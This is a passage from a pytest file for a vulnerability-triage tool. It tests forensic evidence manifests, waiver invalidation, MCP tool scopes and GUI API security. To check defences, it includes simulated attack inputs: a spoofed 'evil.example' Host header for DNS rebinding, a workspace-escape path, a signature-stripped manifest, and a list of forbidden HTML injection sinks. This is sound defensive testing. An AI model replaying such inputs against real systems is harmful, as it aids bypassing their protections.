        "assumptions": {"in_kev": True, "internet_facing": True},
    }

    # 3a. Missing forensic_evidence invalidates deferred, accepted, AND mitigated -> *_invalidated
    for st, expected_inv in (
        ("deferred", "deferred_invalidated"),
        ("accepted", "accepted_invalidated"),
        ("mitigated", "mitigated_invalidated"),
    ):
        dec_st, state_json = _run_triage_with_decision({**base_entry, "status": st})
        assert dec_st == expected_inv
        assert "forensic_triage_missing" in state_json["violated_predicates"]

    # 3b. Non-clean verdict (SUSPICIOUS) invalidates with forensic_triage_not_clean
    dec_st, state_json = _run_triage_with_decision(
        {
            **base_entry,
            "status": "deferred",
            "forensic_evidence": {
                "triage_id": triage_id,
                "manifest_sha256": payload_sha,
                "verdict": VERDICT_SUSPICIOUS,
            },
        }
    )
    assert dec_st == "deferred_invalidated"
    assert "forensic_triage_not_clean" in state_json["violated_predicates"]

    # 3c. Digest mismatch against stored triage_runs invalidates with forensic_triage_digest_mismatch
    wrong_sha = "0" * 64
    dec_st, state_json = _run_triage_with_decision(
        {
            **base_entry,
            "status": "mitigated",
            "forensic_evidence": {
                "triage_id": triage_id,
                "manifest_sha256": wrong_sha,
                "verdict": VERDICT_CLEAN,
            },
        }
    )
    assert dec_st == "mitigated_invalidated"
    assert "forensic_triage_digest_mismatch" in state_json["violated_predicates"]

    # 3d. Valid CLEAN_NO_IOC_DETECTED matching triage_runs passes across deferred, accepted, mitigated!
    for st, expected_valid in (
        ("deferred", "deferred_valid"),
        ("accepted", "accepted_valid"),
        ("mitigated", "mitigated"),
    ):
        dec_st, state_json = _run_triage_with_decision(
            {
                **base_entry,
                "status": st,
                "forensic_evidence": {
                    "triage_id": triage_id,
                    "manifest_sha256": payload_sha,
                    "verdict": VERDICT_CLEAN,
                },
            }
        )
        assert dec_st == expected_valid
        assert state_json["violated_predicates"] == []

    # 3e. Defensive evaluation: malformed forensic_evidence fails closed even under default profile
    bad_reg = DecisionsRegistry([])
    bad_reg.entries.append(
        DecisionEntry(
            id="dec-malformed-fe",
            asset_id="ast-edge-linux-01",
            asset_pattern=None,
            cve_or_rule_id="CVE-2024-3094",
            status="deferred",
            rationale="Malformed test",
            owner="secops",
            created_at=None,
            expires_at=future_exp,
            assumptions={},
            forensic_evidence={"triage_id": "not-valid", "manifest_sha256": "short", "verdict": VERDICT_CLEAN},
        )
    )
    bad_reg._exact_finding_index["cve-2024-3094"] = [(0, bad_reg.entries[0])]
    ev = bad_reg.evaluate({"asset_id": "ast-edge-linux-01"}, {"primary_cve": "CVE-2024-3094"})
    assert ev.matched is True
    assert ev.status == "invalidated"
    assert "forensic_triage_not_clean" in ev.violated_predicates

    # 3f. `vpp defer --triage-manifest`: succeeds on clean bundle, fails closed (exit 2) on tampered/suspicious
    dec_yaml = tmp_path / "decisions.yaml"
    defer_args = get_args(
        [
            "defer",
            "--portable",
            "--asset",
            "edge-api-01.prod.test",
            "--id",
            "CVE-2024-3094",
            "--status",
            "deferred",
            "--rationale",
            "Verified clean triage attached via CLI.",
            "--owner",
            "secops@acme.test",
            "--expires",
            future_exp,
            "--decisions",
            str(dec_yaml),
            "--triage-manifest",
            str(ev_dir),
        ]
    )
    assert run_defer_command(defer_args) == 0
    loaded_reg = DecisionsRegistry.from_file(dec_yaml)
    assert loaded_reg.entries[0].forensic_evidence is not None
    assert loaded_reg.entries[0].forensic_evidence["triage_id"] == triage_id
    assert loaded_reg.entries[0].forensic_evidence["manifest_sha256"] == payload_sha

    # Suspicious bundle rejected by `vpp defer --triage-manifest`
    susp_arts = _write_collected_artifacts_for_plan(plan, tmp_path / "susp_defer_arts", mode="suspicious")
    susp_ev_dir = tmp_path / "susp_defer_ev"
    pack_triage_evidence(plan=plan, artifacts_source=susp_arts, output_dir=susp_ev_dir)
    with pytest.raises(VppError) as defer_exc:
        run_defer_command(
            get_args(
                [
                    "defer",
                    "--portable",
                    "--asset",
                    "edge-api-01.prod.test",
                    "--id",
                    "CVE-2024-3094",
                    "--status",
                    "deferred",
                    "--rationale",
                    "Should fail closed.",
                    "--owner",
                    "secops@acme.test",
                    "--decisions",
                    str(tmp_path / "should_not_write.yaml"),
                    "--triage-manifest",
                    str(susp_ev_dir),
                ]
            )
        )
    assert defer_exc.value.exit_code == 2
    assert not (tmp_path / "should_not_write.yaml").exists()


# ---------------------------------------------------------------------------
# 4. `vpp diff --verify-handoff --fail-on triage-unverified`
# ---------------------------------------------------------------------------


def test_diff_verify_handoff_and_fail_on_triage_unverified(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.chdir(tmp_path)
    db_path = tmp_path / "ws_diff.vpp.db"
    _seed_bod_workspace_db(db_path, run_id="run-base", created_at_utc="2026-06-01T00:00:00Z", include_second_asset=True)
    _seed_bod_workspace_db(
        db_path,
        run_id="run-target",
        created_at_utc="2026-06-02T00:00:00Z",
        include_second_asset=True,
        finding_resolved=True,
    )

    with VppDatabase(db_path, read_only=False) as db:
        logger = LoggerWrapper(log_file=str(tmp_path / "bod_diff_gov.log"))
        pfh = PermFileHandler(
            logger,
            root_dir=tmp_path,
            allowed_roots=[tmp_path],
            enforce_roots_on_read=False,
            enforce_roots_on_write=False,
        )
        ctx = RunContext(
            paths=AppPaths.resolve(portable=True),
            pfh=pfh,
            logger=logger,
            services=Services(db=db, run_id="run-base"),
            db=db,
            run_id="run-base",
        )
        RemediationPass().run(ctx)
        handoff = build_remediation_handoff(db, run_id="run-base", goal="clear-3day")
        save_remediation_handoff(db, handoff)
        handoff_id = handoff["handoff_id"]

    # 4a. Without any triage_runs record -> UNVERIFIED_MISSING and exit code 2
    diff_args = get_args(
        [
            "diff",
            "--portable",
            "run-base",
            "run-target",
            "--db",
            str(db_path),
            "--verify-handoff",
            handoff_id,
            "--fail-on",
            "triage-unverified",
        ]
    )
    assert run_diff_command(diff_args) == 2

    with VppDatabase(db_path, read_only=True) as ro_db:
        rep_missing = DiffEngine(ro_db).compare("run-base", "run-target", verify_handoffs=[handoff_id])
        assert rep_missing.handoff_verifications[0].forensic_triage_status == "UNVERIFIED_MISSING"
        assert "f-3day-linux-01" in rep_missing.handoff_verifications[0].unverified_3day_finding_ids
        assert evaluate_fail_gate(rep_missing, "triage-unverified") == 2

    # 4b. With SUSPICIOUS_ESCALATE_IR triage run -> ESCALATED_IR and exit code 2
    with VppDatabase(db_path, read_only=True) as ro_db:
        plan = build_triage_plan(ro_db, run_id="run-base")
    susp_arts = _write_collected_artifacts_for_plan(plan, tmp_path / "diff_susp_arts", mode="suspicious")
    susp_manifest = pack_triage_evidence(plan=plan, artifacts_source=susp_arts, output_dir=tmp_path / "diff_susp_ev")
    with VppDatabase(db_path, read_only=False) as rw_db:
        save_triage_run(rw_db, run_id="run-base", plan=plan)
        update_triage_run_evidence(
            rw_db, run_id="run-base", triage_id=plan["triage_id"], manifest=susp_manifest, status="PACKED"
        )
        rep_susp = DiffEngine(rw_db).compare("run-base", "run-target", verify_handoffs=[handoff_id])
        assert rep_susp.handoff_verifications[0].forensic_triage_status == "ESCALATED_IR"
        assert evaluate_fail_gate(rep_susp, "triage-unverified") == 2

    # 4c. Replace with verified CLEAN_NO_IOC_DETECTED triage run -> VERIFIED_CLEAN and exit code 0!
    clean_arts = _write_collected_artifacts_for_plan(plan, tmp_path / "diff_clean_arts", mode="clean")
    clean_manifest = pack_triage_evidence(plan=plan, artifacts_source=clean_arts, output_dir=tmp_path / "diff_clean_ev")
    with VppDatabase(db_path, read_only=False) as rw_db:
        update_triage_run_evidence(
            rw_db, run_id="run-base", triage_id=plan["triage_id"], manifest=clean_manifest, status="VERIFIED"
        )
        rep_clean = DiffEngine(rw_db).compare("run-base", "run-target", verify_handoffs=[handoff_id])
        assert rep_clean.handoff_verifications[0].forensic_triage_status == "VERIFIED_CLEAN"
        assert rep_clean.handoff_verifications[0].unverified_3day_finding_ids == []
        assert evaluate_fail_gate(rep_clean, "triage-unverified") == 0

    assert run_diff_command(diff_args) == 0


# ---------------------------------------------------------------------------
# 5. Decision Defense Dossier Markdown + HTML Forensic Triage Ledger
# ---------------------------------------------------------------------------


def test_dossier_renders_forensic_triage_ledger_and_handles_premigration_db(tmp_path: Path) -> None:
    db_path = _seed_bod_workspace_db(tmp_path / "ws_dossier.vpp.db")
    with VppDatabase(db_path, read_only=True) as ro_db:
        plan = build_triage_plan(ro_db, run_id="run-bod-01")
    clean_arts = _write_collected_artifacts_for_plan(plan, tmp_path / "dos_arts", mode="clean")
    ev_dir = tmp_path / "dos_ev"
    manifest = pack_triage_evidence(plan=plan, artifacts_source=clean_arts, output_dir=ev_dir)
    triage_id = manifest["triage_id"]
    payload_sha = manifest["integrity"]["payload_sha256"]

    with VppDatabase(db_path, read_only=False) as rw_db:
        save_triage_run(rw_db, run_id="run-bod-01", plan=plan, bundle_path=str(ev_dir))
        update_triage_run_evidence(
            rw_db, run_id="run-bod-01", triage_id=triage_id, manifest=manifest, status="VERIFIED"
        )
        md_text = render_dossier_markdown(rw_db, "run-bod-01")
        html_text = render_dossier_html(rw_db, "run-bod-01")

    assert "BOD 26-04 3-Day Forensic Triage Readiness & Evidence Ledger" in md_text
    assert triage_id in md_text
    assert VERDICT_CLEAN in md_text
    assert payload_sha in md_text

    assert "BOD 26-04 3-Day Forensic Triage Readiness &amp; Evidence Ledger" in html_text
    assert triage_id in html_text
    assert VERDICT_CLEAN in html_text
    assert payload_sha in html_text

    # Pre-migration DB without triage_runs table must still render cleanly without crashing
    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute("DROP TABLE triage_runs")
    with VppDatabase(db_path, read_only=True) as ro_db:
        md_pre = render_dossier_markdown(ro_db, "run-bod-01")
        html_pre = render_dossier_html(ro_db, "run-bod-01")
    assert "3-Day Tier Findings in Scope:" in md_pre
    assert "No forensic triage plans" in html_pre


# ---------------------------------------------------------------------------
# 6. MCP Parity (13 Tools / 6 Scopes), Scope Gates & Atomic Rollback
# ---------------------------------------------------------------------------


def test_mcp_triage_tools_scopes_and_atomic_rollback(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    assert VALID_MCP_SCOPES == frozenset({"read", "export", "handoff", "defer", "scan", "triage"})
    assert WRITE_MCP_SCOPES == frozenset({"export", "handoff", "defer", "scan", "triage"})
    with pytest.raises(ValueError):
        parse_mcp_scopes("read,triage", allow_write=False)

    ws_dir = tmp_path / "mcp_ws"
    ws_dir.mkdir(parents=True, exist_ok=True)
    db_path = _seed_bod_workspace_db(ws_dir / "ws_mcp.vpp.db")

    # 6a. Read-only MCP server exposes 8 tools including vpp_list_triage_runs and blocks vpp_create_triage_plan
    ro_srv = VppMcpServer(McpServerConfig(db_path=db_path, allow_write=False, workspace_root=ws_dir))
    ro_resps = _rpc_stdio_exchange(
        ro_srv,
        [
            {"jsonrpc": "2.0", "id": 1, "method": "tools/list", "params": {}},
            {
                "jsonrpc": "2.0",
                "id": 2,
                "method": "tools/call",
                "params": {"name": "vpp_list_triage_runs", "arguments": {"run_id": "run-bod-01"}},
            },
            {
                "jsonrpc": "2.0",
                "id": 3,
                "method": "tools/call",
                "params": {"name": "vpp_create_triage_plan", "arguments": {"run_id": "run-bod-01"}},
            },
        ],
    )
    by_id = {r["id"]: r for r in ro_resps}
    ro_names = [t["name"] for t in by_id[1]["result"]["tools"]]
    assert len(ro_names) == 8
    assert "vpp_list_triage_runs" in ro_names
    assert "vpp_create_triage_plan" not in ro_names
    sc_list = by_id[2]["result"]["structuredContent"]
    assert sc_list["three_day_total"] == 1
    assert sc_list["triage_run_count"] == 0
    assert "error" in by_id[3]

    # 6b. Write-enabled server WITHOUT "triage" scope rejects vpp_create_triage_plan
    no_triage_disp = McpToolDispatcher(
        McpServerConfig(
            db_path=db_path,
            allow_write=True,
            mcp_scopes=parse_mcp_scopes("read,handoff", allow_write=True),
            workspace_root=ws_dir,
        )
    )
    with pytest.raises(ToolDisabledError):
        no_triage_disp.call_tool("vpp_create_triage_plan", {"run_id": "run-bod-01"})

    # 6c. Full write server exposes 13 tools; vpp_create_triage_plan writes kit + DB + MCP_TRIAGE_PLAN_CREATED
    rw_disp = McpToolDispatcher(
        McpServerConfig(db_path=db_path, allow_write=True, workspace_root=ws_dir)
    )
    assert len(rw_disp.list_tools()) == 13

    # Workspace escape traversal rejected before touching DB
    escape_res = rw_disp.call_tool(
        "vpp_create_triage_plan",
        {"run_id": "run-bod-01", "output_dir": str(tmp_path / "outside_escape")},
    )
    assert escape_res["isError"] is True
    with VppDatabase(db_path, read_only=True) as ro_db:
        assert list_triage_runs(ro_db, run_id="run-bod-01") == []

    # Atomic rollback on post-save error (inject failure in write_triage_plan_kit)
    import vulnparse_pin.mcp.tools as mcp_tools_mod

    def _boom_write_kit(*_a: Any, **_kw: Any) -> Dict[str, str]:
        raise RuntimeError("simulated disk full during kit write")

    monkeypatch.setattr(mcp_tools_mod, "write_triage_plan_kit", _boom_write_kit)
    fail_out = ws_dir / "triage_rollback_dir"
    rb_res = rw_disp.call_tool(
        "vpp_create_triage_plan",
        {"run_id": "run-bod-01", "output_dir": str(fail_out)},
    )
    assert rb_res["isError"] is True
    assert not fail_out.exists()
    with VppDatabase(db_path, read_only=True) as ro_db:
        assert list_triage_runs(ro_db, run_id="run-bod-01") == []
        ev_cnt = ro_db.execute(
            "SELECT COUNT(*) FROM ledger_events WHERE run_id = ? AND event_type = 'MCP_TRIAGE_PLAN_CREATED'",
            ["run-bod-01"],
        ).fetchone()[0]
        assert ev_cnt == 0
    monkeypatch.undo()

    # Happy path creates kit + persists DB + ledger event
    ok_out = ws_dir / "triage_kit_mcp"
    ok_res = rw_disp.call_tool(
        "vpp_create_triage_plan",
        {"run_id": "run-bod-01", "output_dir": str(ok_out)},
    )
    assert ok_res["isError"] is False
    sc_ok = ok_res["structuredContent"]
    assert sc_ok["recorded_in_db"] is True
    assert sc_ok["ledger_event_type"] == "MCP_TRIAGE_PLAN_CREATED"
    assert (ok_out / "triage_plan.json").is_file()

    # Verify vpp_list_triage_runs now sees it
    list_after = rw_disp.call_tool("vpp_list_triage_runs", {"run_id": "run-bod-01"})
    assert list_after["structuredContent"]["triage_run_count"] == 1
    assert list_after["structuredContent"]["covered_3day_findings"] == 1


# ---------------------------------------------------------------------------
# 7. GUI `/api/triage-runs` Security Headers, Pre-Migration RO DB & Workbench HTML
# ---------------------------------------------------------------------------


def test_gui_api_triage_runs_headers_premigration_ro_and_workbench_invariants(
    tmp_path: Path,
) -> None:
    from vulnparse_pin.ui.gui_server import GuiServerConfig

    ws_dir = tmp_path / "gui_ws"
    ws_dir.mkdir(parents=True, exist_ok=True)
    db_path = _seed_bod_workspace_db(ws_dir / "ws_gui.vpp.db")
    with VppDatabase(db_path, read_only=False) as rw_db:
        plan = build_triage_plan(rw_db, run_id="run-bod-01")
        save_triage_run(rw_db, run_id="run-bod-01", plan=plan)

    cfg = GuiServerConfig(db_path=db_path, run_id="run-bod-01", allow_write=False, workspace_root=ws_dir)
    with _running_gui_server(cfg) as srv:
        port = srv.server_address[1]
        conn = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
        try:
            conn.request("GET", "/api/triage-runs", headers={"Host": f"127.0.0.1:{port}"})
            resp = conn.getresponse()
            body = json.loads(resp.read().decode("utf-8"))
            assert resp.status == 200
            assert resp.getheader("X-Content-Type-Options") == "nosniff"
            assert resp.getheader("X-Frame-Options") == "DENY"
            assert resp.getheader("Cache-Control") == "no-store"
            assert "connect-src 'self'" in (resp.getheader("Content-Security-Policy") or "")
            assert body["ok"] is True
            assert body["three_day_total"] == 1
            assert body["covered_3day_findings"] == 1
            assert len(body["triage_runs"]) == 1

            # Invalid limit / duplicate param / unknown param rejected fail-closed with 400
            for bad_qs in ("?limit=99999", "?limit=1&limit=2", "?unknown=1"):
                conn.request("GET", f"/api/triage-runs{bad_qs}", headers={"Host": f"127.0.0.1:{port}"})
                resp_bad = conn.getresponse()
                resp_bad.read()
                assert resp_bad.status == 400

            # Host rebinding rejected fail-closed with 403
            conn.request("GET", "/api/triage-runs", headers={"Host": "evil.example:80"})
            resp_host = conn.getresponse()
            resp_host.read()
            assert resp_host.status == 403
        finally:
            conn.close()

    # Pre-migration RO DB compatibility (triage_runs table absent)
    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute("DROP TABLE triage_runs")
    os.chmod(db_path, 0o400)
    try:
        with _running_gui_server(cfg) as srv:
            port = srv.server_address[1]
            conn = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
            try:
                conn.request("GET", "/api/triage-runs", headers={"Host": f"127.0.0.1:{port}"})
                resp = conn.getresponse()
                body = json.loads(resp.read().decode("utf-8"))
                assert resp.status == 200
                assert body["ok"] is True
                assert body["three_day_total"] == 1
                assert body["triage_runs"] == []
            finally:
                conn.close()
    finally:
        os.chmod(db_path, 0o600)

    # Workbench HTML invariants across all 4 modes
    snap = json.dumps({"run_id": "run-bod-01", "findings": [], "actions": []})
    for label, html_doc in (
        ("mcp", render_workbench_html(mode="mcp")),
        ("loopback-ro", render_workbench_html(mode="loopback", csrf_token="c-ro", allow_write=False)),
        ("loopback-rw", render_workbench_html(mode="loopback", csrf_token="c-rw", allow_write=True)),
        ("static-simulator", render_workbench_html(mode="static-simulator", embedded_snapshot_json=snap)),
    ):
        assert len(html_doc.encode("utf-8")) < 200_000, f"{label} exceeded size budget"
        low = html_doc.lower()
        for forbidden in ("innerhtml", "outerhtml", "document.write", "http://", "https://"):
            assert forbidden not in low, f"{forbidden} present in {label}"
        assert 'id="vpp-triage-readiness"' in html_doc


# ---------------------------------------------------------------------------
# 8. Packaging CLI Assets (`generate_cli_assets.py`) for All 14 Subcommands
# ---------------------------------------------------------------------------


def test_packaging_generate_cli_assets_all_14_subcommands_and_shell_syntax(tmp_path: Path) -> None:
    parser, subs = build_parser()
    assert len(subs) == 14
    assert "triage" in subs

    repo_root = Path(__file__).resolve().parents[1]
    gen_script = repo_root / "packaging" / "generate_cli_assets.py"
    out_dir = tmp_path / "cli_assets"
    proc = subprocess.run(
        [sys.executable, str(gen_script), "--out-dir", str(out_dir)],
        capture_output=True,
        text=True,
        check=False,
    )
    assert proc.returncode == 0, f"generate_cli_assets failed:\nSTDOUT:\n{proc.stdout}\nSTDERR:\n{proc.stderr}"

    root_man = (out_dir / "vpp.1").read_text(encoding="utf-8").replace(r"\-", "-")
    for needle in ("triage", "plan", "pack", "verify", "--triage-manifest", "--collection-workspace", "--artifacts-dir", "triage-unverified"):
        assert needle in root_man, f"Missing {needle!r} in vpp.1"

    bash_comp = out_dir / "vpp.bash"
    assert bash_comp.is_file()
    bash_text = bash_comp.read_text(encoding="utf-8")
    for needle in ("triage", "--triage-manifest", "--collection-workspace", "--artifacts-dir", "--emit-decision-fragment", "triage-unverified"):
        assert needle in bash_text, f"Missing {needle!r} in vpp.bash"

    bash_check = subprocess.run(["bash", "-n", str(bash_comp)], capture_output=True, text=True, check=False)
    assert bash_check.returncode == 0, f"bash -n failed:\n{bash_check.stderr}"

    assert (out_dir / "_vpp").is_file()
    assert (out_dir / "vpp.fish").is_file()
    fish_text = (out_dir / "vpp.fish").read_text(encoding="utf-8")
    assert "triage-manifest" in fish_text
    assert "__vpp_needs_nested triage plan pack verify" in fish_text
    assert re.search(r"\btriage\b", root_man) is not None


# ---------------------------------------------------------------------------
# 9. Post-Audit Adversarial Gate Tests (R5-AUD-01, 02, 03, 06, 07)
# ---------------------------------------------------------------------------


def test_r5_aud_01_strict_db_scope_attestation_and_verify_db_guards(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from types import SimpleNamespace

    monkeypatch.chdir(tmp_path)
    db_path = _seed_bod_workspace_db(tmp_path / "ws_aud01.vpp.db", include_second_asset=True)
    with VppDatabase(db_path, read_only=True) as ro_db:
        plan = build_triage_plan(ro_db, run_id="run-bod-01")

    clean_arts = _write_collected_artifacts_for_plan(plan, tmp_path / "aud01_clean_arts", mode="clean")
    clean_dir = tmp_path / "aud01_clean_ev"
    signed_manifest = pack_triage_evidence(
        plan=plan,
        artifacts_source=clean_arts,
        output_dir=clean_dir,
        hmac_key=b"aud01-signing-key",
    )
    triage_id = signed_manifest["triage_id"]
    payload_sha = signed_manifest["integrity"]["payload_sha256"]
    future_exp = _future_iso_date(90)

    waiver_entry = {
        "id": "dec-aud01-3day",
        "asset_id": "ast-edge-linux-01",
        "cve_or_rule_id": "CVE-2024-3094",
        "status": "deferred",
        "rationale": "Audited waiver test.",
        "owner": "secops@acme.test",
        "expires_at": future_exp,
        "assumptions": {"in_kev": True, "internet_facing": True},
        "forensic_evidence": {
            "triage_id": triage_id,
            "manifest_sha256": payload_sha,
            "verdict": VERDICT_CLEAN,
        },
    }

    logger = LoggerWrapper(log_file=str(tmp_path / "aud01.log"))
    pfh = PermFileHandler(
        logger,
        root_dir=tmp_path,
        allowed_roots=[tmp_path],
        enforce_roots_on_read=False,
        enforce_roots_on_write=False,
    )

    def _eval_db(dec_entry: Dict[str, Any]) -> Tuple[str, Dict[str, Any]]:
        reg = DecisionsRegistry([dec_entry])
        with VppDatabase(db_path, read_only=False) as db:
            ctx = RunContext(
                paths=AppPaths.resolve(portable=True),
                pfh=pfh,
                logger=logger,
                services=Services(db=db, run_id="run-bod-01", decisions_registry=reg),
                db=db,
                run_id="run-bod-01",
                decisions_registry=reg,
            )
            TriageDecisionPass(profile="bod-26-04", decisions_registry=reg).run(ctx)
            row = db.execute(
                "SELECT decision_status, assumed_state_json FROM triage_decisions WHERE run_id = ? AND finding_id = ?",
                ["run-bod-01", "f-3day-linux-01"],
            ).fetchone()
            assert row is not None
            return str(row[0]), json.loads(str(row[1]))

    # (a) Empty triage_runs table -> forensic_triage_unregistered
    st, sj = _eval_db(waiver_entry)
    assert st == "deferred_invalidated"
    assert "forensic_triage_unregistered" in sj["violated_predicates"]

    # (b) Nonexistent triage_id when another run exists -> forensic_triage_unregistered
    with VppDatabase(db_path, read_only=False) as rw_db:
        save_triage_run(rw_db, run_id="run-bod-01", plan=plan, bundle_path=str(clean_dir))
        update_triage_run_evidence(
            rw_db, run_id="run-bod-01", triage_id=triage_id, manifest=signed_manifest, status="PACKED"
        )
    fake_tid_entry = {
        **waiver_entry,
        "forensic_evidence": {
            "triage_id": "trg_v1_deadbeefdeadbeef",
            "manifest_sha256": payload_sha,
            "verdict": VERDICT_CLEAN,
        },
    }
    st, sj = _eval_db(fake_tid_entry)
    assert st == "deferred_invalidated"
    assert "forensic_triage_unregistered" in sj["violated_predicates"]

    # (c) Clean triage_id scoped to ANOTHER asset / ANOTHER finding -> forensic_triage_scope_mismatch
    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute(
            "UPDATE triage_runs SET target_asset_ids_json = ? WHERE run_id = ? AND triage_id = ?",
            [json.dumps(["ast-internal-02"]), "run-bod-01", triage_id],
        )
    st, sj = _eval_db(waiver_entry)
    assert st == "deferred_invalidated"
    assert "forensic_triage_scope_mismatch" in sj["violated_predicates"]

    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute(
            "UPDATE triage_runs SET target_asset_ids_json = ?, target_finding_ids_json = ? WHERE run_id = ? AND triage_id = ?",
            [json.dumps(["ast-edge-linux-01"]), json.dumps(["f-other-finding"]), "run-bod-01", triage_id],
        )
    st, sj = _eval_db(waiver_entry)
    assert st == "deferred_invalidated"
    assert "forensic_triage_scope_mismatch" in sj["violated_predicates"]

    # (d) Clean triage_id registered ONLY on another run_id -> forensic_triage_unregistered
    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute(
            "UPDATE triage_runs SET run_id = ?, target_finding_ids_json = ? WHERE triage_id = ?",
            ["run-other-99", json.dumps(["f-3day-linux-01"]), triage_id],
        )
    st, sj = _eval_db(waiver_entry)
    assert st == "deferred_invalidated"
    assert "forensic_triage_unregistered" in sj["violated_predicates"]

    # Restore exact run/asset/finding scope -> now valid!
    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute(
            "UPDATE triage_runs SET run_id = ? WHERE triage_id = ?",
            ["run-bod-01", triage_id],
        )
    st, sj = _eval_db(waiver_entry)
    assert st == "deferred_valid"
    assert sj["violated_predicates"] == []

    # (e) _run_scan_result fallback without DB MUST also fail closed (forensic_triage_unregistered)
    sr_finding = SimpleNamespace(
        finding_id="f-3day-linux-01",
        cves=["CVE-2024-3094"],
        ghsa_ids=[],
        cwes=["CWE-78"],
        severity="Critical",
        detection_mode="credentialed_host",
        signal_reliability=1.0,
        exploit_evidence=True,
        verified_exploit=True,
        cisa_kev=True,
        in_kev=True,
        epss_score=0.97,
        epss_percentile=0.99,
        cvss_score=10.0,
        cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
        cvss_version="3.1",
        package_purl="pkg:deb/debian/xz-utils@5.6.0",
        scanner_sig="nessus:1",
    )
    sr_asset = SimpleNamespace(
        asset_id="ast-edge-linux-01",
        hostname="edge-api-01.prod.test",
        ip_address="198.51.100.10",
        internet_facing=True,
        declared_criticality="critical",
        findings=[sr_finding],
    )
    sr_scan = SimpleNamespace(
        assets=[sr_asset],
        derived={
            "Scoring@3.0": SimpleNamespace(
                data={
                    "scored_findings": {
                        "f-3day-linux-01": {
                            "operational_score": 9.9,
                            "score_trace": {
                                "scoring_track": "cve_threat",
                                "in_kev": True,
                                "verified_exploit": True,
                                "epss_score": 0.97,
                                "epss_percentile": 0.99,
                                "cvss_score": 10.0,
                                "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
                                "cvss_version": "3.1",
                                "internet_facing": True,
                            },
                        }
                    }
                }
            ),
            "ACI@2.0": SimpleNamespace(
                data={
                    "finding_semantics": {
                        "f-3day-linux-01": {
                            "capabilities": ["remote_execution"],
                            "chain_candidates": ["rce_to_root"],
                            "matched_tokens": ["rce"],
                        }
                    }
                }
            ),
        },
    )
    sr_ctx = RunContext(
        paths=AppPaths.resolve(portable=True),
        pfh=pfh,
        logger=logger,
        services=Services(),
    )
    sr_res = TriageDecisionPass(
        profile="bod-26-04",
        decisions_registry=DecisionsRegistry([waiver_entry]),
    )._run_scan_result(sr_ctx, sr_scan)
    assert sr_res.data["decisions"]["f-3day-linux-01"]["sla_bucket"] == "3-day + Forensic Triage"
    assert sr_res.data["decisions"]["f-3day-linux-01"]["decision_status"] == "deferred_invalidated"
    assert "forensic_triage_unregistered" in sr_res.data["decisions"]["f-3day-linux-01"]["rationale_summary"]

    # (f) `vpp defer --triage-manifest` rejects mismatched --asset-id and mismatched CVE
    monkeypatch.setenv(TRIAGE_HMAC_ENV, "aud01-signing-key")
    with pytest.raises(VppError) as bad_aid_exc:
        run_defer_command(
            get_args(
                [
                    "defer",
                    "--portable",
                    "--asset",
                    "edge-api-01.prod.test",
                    "--asset-id",
                    "ast-internal-02",
                    "--id",
                    "CVE-2024-3094",
                    "--status",
                    "deferred",
                    "--rationale",
                    "Wrong asset id",
                    "--owner",
                    "secops",
                    "--decisions",
                    str(tmp_path / "defer_bad_aid.yaml"),
                    "--triage-manifest",
                    str(clean_dir),
                ]
            )
        )
    assert bad_aid_exc.value.exit_code == 2
    assert not (tmp_path / "defer_bad_aid.yaml").exists()

    with pytest.raises(VppError) as bad_cve_exc:
        run_defer_command(
            get_args(
                [
                    "defer",
                    "--portable",
                    "--asset",
                    "edge-api-01.prod.test",
                    "--asset-id",
                    "ast-edge-linux-01",
                    "--id",
                    "CVE-2024-9999",
                    "--status",
                    "deferred",
                    "--rationale",
                    "Wrong CVE",
                    "--owner",
                    "secops",
                    "--decisions",
                    str(tmp_path / "defer_bad_cve.yaml"),
                    "--triage-manifest",
                    str(clean_dir),
                ]
            )
        )
    assert bad_cve_exc.value.exit_code == 2
    assert not (tmp_path / "defer_bad_cve.yaml").exists()

    # (g) `vpp triage verify --db` refuses both (g1) digest mismatch and (g2) signed->unsigned downgrade
    monkeypatch.delenv(TRIAGE_HMAC_ENV, raising=False)
    unsigned_dir = tmp_path / "aud01_unsigned_ev"
    pack_triage_evidence(plan=plan, artifacts_source=clean_arts, output_dir=unsigned_dir)
    with pytest.raises(VppError) as ow_exc:
        run_triage_command(
            get_args(
                [
                    "triage",
                    "verify",
                    "--portable",
                    str(unsigned_dir),
                    "--db",
                    str(db_path),
                ]
            )
        )
    assert ow_exc.value.exit_code == 1
    with VppDatabase(db_path, read_only=True) as ro_db:
        tr_after = get_triage_run(ro_db, triage_id=triage_id, run_id="run-bod-01")
        assert tr_after is not None and tr_after["status"] == "PACKED"

    # (g2) Same canonical payload_sha256 with HMAC stripped MUST still be refused!
    import shutil

    stripped_dir = tmp_path / "aud01_stripped_sig_ev"
    shutil.copytree(clean_dir, stripped_dir)
    stripped_manifest = json.loads((stripped_dir / "triage_evidence_manifest.json").read_text(encoding="utf-8"))
    stripped_manifest["integrity"].pop("signature_alg", None)
    stripped_manifest["integrity"].pop("hmac_sha256", None)
    (stripped_dir / "triage_evidence_manifest.json").write_text(
        json.dumps(stripped_manifest, indent=2, sort_keys=True) + "\n",
        encoding="utf-8",
    )
    with pytest.raises(VppError) as strip_exc:
        run_triage_command(
            get_args(
                [
                    "triage",
                    "verify",
                    "--portable",
                    str(stripped_dir),
                    "--db",
                    str(db_path),
                ]
            )
        )
    assert strip_exc.value.exit_code == 1
    with VppDatabase(db_path, read_only=True) as ro_db:
        tr_after_strip = get_triage_run(ro_db, triage_id=triage_id, run_id="run-bod-01")
        assert tr_after_strip is not None and tr_after_strip["status"] == "PACKED"

    # (h) `vpp triage verify --db --fail-on suspicious` exits 2 WITHOUT mutating triage_runs
    susp_arts = _write_collected_artifacts_for_plan(plan, tmp_path / "aud01_susp_arts", mode="suspicious")
    susp_dir = tmp_path / "aud01_susp_ev"
